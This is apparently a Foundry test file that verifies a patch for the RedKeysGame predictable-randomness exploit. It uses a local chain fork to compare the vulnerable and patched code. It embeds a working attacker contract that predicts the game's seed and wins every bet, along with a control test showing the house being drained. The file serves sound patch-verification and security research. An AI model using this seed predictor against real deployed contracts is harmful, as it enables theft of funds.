// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "forge-std/interfaces/IERC20.sol";

// Patch verification for the RedKeysGame (May 2024) predictable-randomness exploit.
//
// The fix (patch/fix.diff): playGame() only takes the stake and records the bet with its
// block number (betBlocks[id]). The new settleGame(id) rolls in a LATER block from
// blockhash(betBlock) and the bet id, so the result cannot be computed while the bet runs.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-05-RedKeysCoin_exp --match-path test/RedKeysCoin_patch.sol -vv

interface IRedKeysGame {
    struct Bet {
        uint256 id;
        uint256 amount;
        uint256 timestamp;
        address player;
        uint16 choice;
        uint16 result;
        uint16 ratio;
        uint16 benefit;
    }

    function playGame(uint16 choice, uint16 ratio, uint256 amount) external;
    function counter() external view returns (uint256);
    function getById(uint256 id) external view returns (Bet memory);
    function earnings(address player) external view returns (uint256);
}

interface IRedKeysGamePatched is IRedKeysGame {
    function settleGame(uint256 id) external;
    function betBlocks(uint256 id) external view returns (uint256);
}

IRedKeysGamePatched constant GAME = IRedKeysGamePatched(0x71e3056aa4985de9f5441f079E6C74454A3C95f0);
IERC20 constant COIN = IERC20(0x00e62b6CCf1fe3e5E01CE07F6232d7F378518b6b);

/// The DeFiHackLabs attack from test/RedKeysCoin_exp.sol (the test's inline loop and its
/// randomNumber() predictor), moved into its own contract so it can run against both versions.
contract RedKeysAttacker {
    function run() external {
        COIN.approve(address(GAME), type(uint256).max);
        for (uint256 i = 0; i < 50; i++) {
            uint256 counter = GAME.counter();
            uint16 betResultExpectation = uint16(randomNumber(counter + 1)) % 2;
            GAME.playGame(betResultExpectation, 2, 1e9);
        }
    }

    function randomNumber(uint256 counter) internal view returns (uint256) {
        uint256 seed = uint256(
            keccak256(
                abi.encodePacked(
                    counter + block.timestamp + block.prevrandao
                        + ((uint256(keccak256(abi.encodePacked(block.coinbase)))) / (block.timestamp)) + block.gaslimit
                        + ((uint256(keccak256(abi.encodePacked(address(this))))) / (block.timestamp)) + block.number
                )
            )
        );
        return (seed - ((seed / 1000) * 1000));
    }
}

contract RedKeysCoinPatchTest is Test {
    uint256 constant BET = 1e9;
    string constant PATCHED_RUNTIME = "patch/runtime/0x71e3056aa4985de9f5441f079e6c74454a3c95f0.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_079_951);
        vm.label(address(GAME), "RedKeysGame");
        vm.label(address(COIN), "REDKEYS");
    }

    function _applyPatch() internal {
        vm.etch(address(GAME), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attacker(uint256 bankroll) internal returns (RedKeysAttacker attacker) {
        attacker = new RedKeysAttacker();
        deal(address(COIN), address(attacker), bankroll);
    }

    /// The same roll the patched settleGame() computes, recomputed here to check payouts.
    function _patchedResult(bytes32 hash, uint256 id, uint16 ratio) internal pure returns (uint16) {
        uint256 seed = uint256(keccak256(abi.encodePacked(hash, id)));
        return uint16(seed % 1000) % ratio;
    }

    /// Control: on the original code every predicted bet wins 3x and the house is drained.
    function test_vulnerable_exploitDrainsHouse() public {
        RedKeysAttacker attacker = _attacker(BET);
        uint256 houseBefore = COIN.balanceOf(address(GAME));
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker REDKEYS", COIN.balanceOf(address(attacker)), 4);
        emit log_named_decimal_uint("vulnerable: house lost", houseBefore - COIN.balanceOf(address(GAME)), 4);
        assertEq(COIN.balanceOf(address(attacker)), 101 * BET, "50 wins: 1e9 -> 1.01e11");
        assertEq(houseBefore - COIN.balanceOf(address(GAME)), 100 * BET, "house loses 1e11");
    }

    /// Same attack, same bankroll, patched code: the first bet pays nothing, the second
    /// cannot be funded, the whole run reverts and the house keeps its REDKEYS.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        RedKeysAttacker attacker = _attacker(BET);
        uint256 houseBefore = COIN.balanceOf(address(GAME));
        uint256 counterBefore = GAME.counter();

        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker REDKEYS", COIN.balanceOf(address(attacker)), 4);
        emit log_named_decimal_uint("patched: house REDKEYS", COIN.balanceOf(address(GAME)), 4);
        assertEq(COIN.balanceOf(address(attacker)), BET, "attacker keeps only its own 1e9");
        assertEq(COIN.balanceOf(address(GAME)), houseBefore, "house is not drained");
        assertEq(GAME.counter(), counterBefore, "no bet survived the revert");
    }

    /// Even with a bankroll for all 50 bets, predicting the old seed gives no edge: no bet
    /// pays in the attack transaction, and settled in the next block they win only when the
    /// roll from blockhash(betBlock) matches -- like any coin-flip pick. (The game's own pay
    /// table, 3x on a 1-in-2 bet, is unchanged by the fix.)
    function test_patched_predictionGivesNoEdge() public {
        _applyPatch();
        RedKeysAttacker attacker = _attacker(50 * BET);
        uint256 houseBefore = COIN.balanceOf(address(GAME));
        uint256 firstId = GAME.counter() + 1;

        attacker.run();
        assertEq(COIN.balanceOf(address(attacker)), 0, "no payout in the betting transaction");
        assertEq(COIN.balanceOf(address(GAME)), houseBefore + 50 * BET, "house holds all 50 stakes");

        uint256 betBlock = block.number;
        bytes32 hash = keccak256("bet block hash"); // a fixed stand-in for the real hash
        vm.roll(betBlock + 1);
        vm.setBlockhash(betBlock, hash);

        uint256 wins;
        for (uint256 id = firstId; id < firstId + 50; id++) {
            IRedKeysGame.Bet memory bet = GAME.getById(id);
            if (_patchedResult(hash, id, 2) == bet.choice) wins++;
            GAME.settleGame(id);
            assertEq(GAME.getById(id).result, _patchedResult(hash, id, 2), "result recorded");
        }
        emit log_named_uint("patched: predicted bets that won", wins);
        emit log_named_decimal_uint("patched: attacker REDKEYS after settling", COIN.balanceOf(address(attacker)), 4);
        assertEq(COIN.balanceOf(address(attacker)), wins * 3 * BET, "paid exactly 3x per real win");
        assertLt(wins, 50, "the prediction no longer wins every bet");
    }

    /// An honest bet still works: stake in, settle from the next block, paid 3x or burned.
    function test_patched_honestBetSettlesNextBlock() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(COIN), alice, BET);
        vm.startPrank(alice);
        COIN.approve(address(GAME), type(uint256).max);
        GAME.playGame(1, 2, BET);
        vm.stopPrank();

        uint256 id = GAME.counter();
        uint256 betBlock = block.number;
        assertEq(GAME.betBlocks(id), betBlock, "bet committed");
        assertEq(COIN.balanceOf(alice), 0, "stake taken, nothing paid yet");

        vm.expectRevert(bytes("Settle from the next block"));
        GAME.settleGame(id);

        bytes32 hash = keccak256("alice block");
        vm.roll(betBlock + 1);
        vm.setBlockhash(betBlock, hash);
        uint256 houseBefore = COIN.balanceOf(address(GAME)); // holds alice's stake
        GAME.settleGame(id); // anyone may settle; the payout goes to the player

        uint16 result = _patchedResult(hash, id, 2);
        assertEq(GAME.getById(id).result, result);
        if (result == 1) {
            assertEq(COIN.balanceOf(alice), 3 * BET, "winner paid 3x");
            assertEq(houseBefore - COIN.balanceOf(address(GAME)), 3 * BET, "house pays 3x");
            assertEq(GAME.earnings(alice), 3 * BET);
        } else {
            assertEq(COIN.balanceOf(alice), 0, "loser paid nothing");
            assertEq(houseBefore - COIN.balanceOf(address(GAME)), BET / 2, "loss burns amount / ratio");
        }
        emit log_named_uint("patched: honest bet result (choice 1)", result);

        vm.expectRevert(bytes("No pending bet"));
        GAME.settleGame(id);
    }

    /// A bet left unsettled for more than 256 blocks is lost, so a losing player gains nothing
    /// by waiting for blockhash() to expire.
    function test_patched_expiredBetIsLost() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(address(COIN), bob, BET);
        vm.startPrank(bob);
        COIN.approve(address(GAME), type(uint256).max);
        GAME.playGame(0, 2, BET);
        vm.stopPrank();

        uint256 id = GAME.counter();
        vm.roll(block.number + 300);
        uint256 houseBefore = COIN.balanceOf(address(GAME));
        GAME.settleGame(id);
        assertEq(GAME.betBlocks(id), 0, "bet settled");
        assertEq(COIN.balanceOf(bob), 0, "expired bet pays nothing");
        // the loss branch burns amount / ratio from the house (totalSupply is not in the fork snapshot)
        assertEq(houseBefore - COIN.balanceOf(address(GAME)), BET / 2, "expired bet is settled as a loss");
    }
}
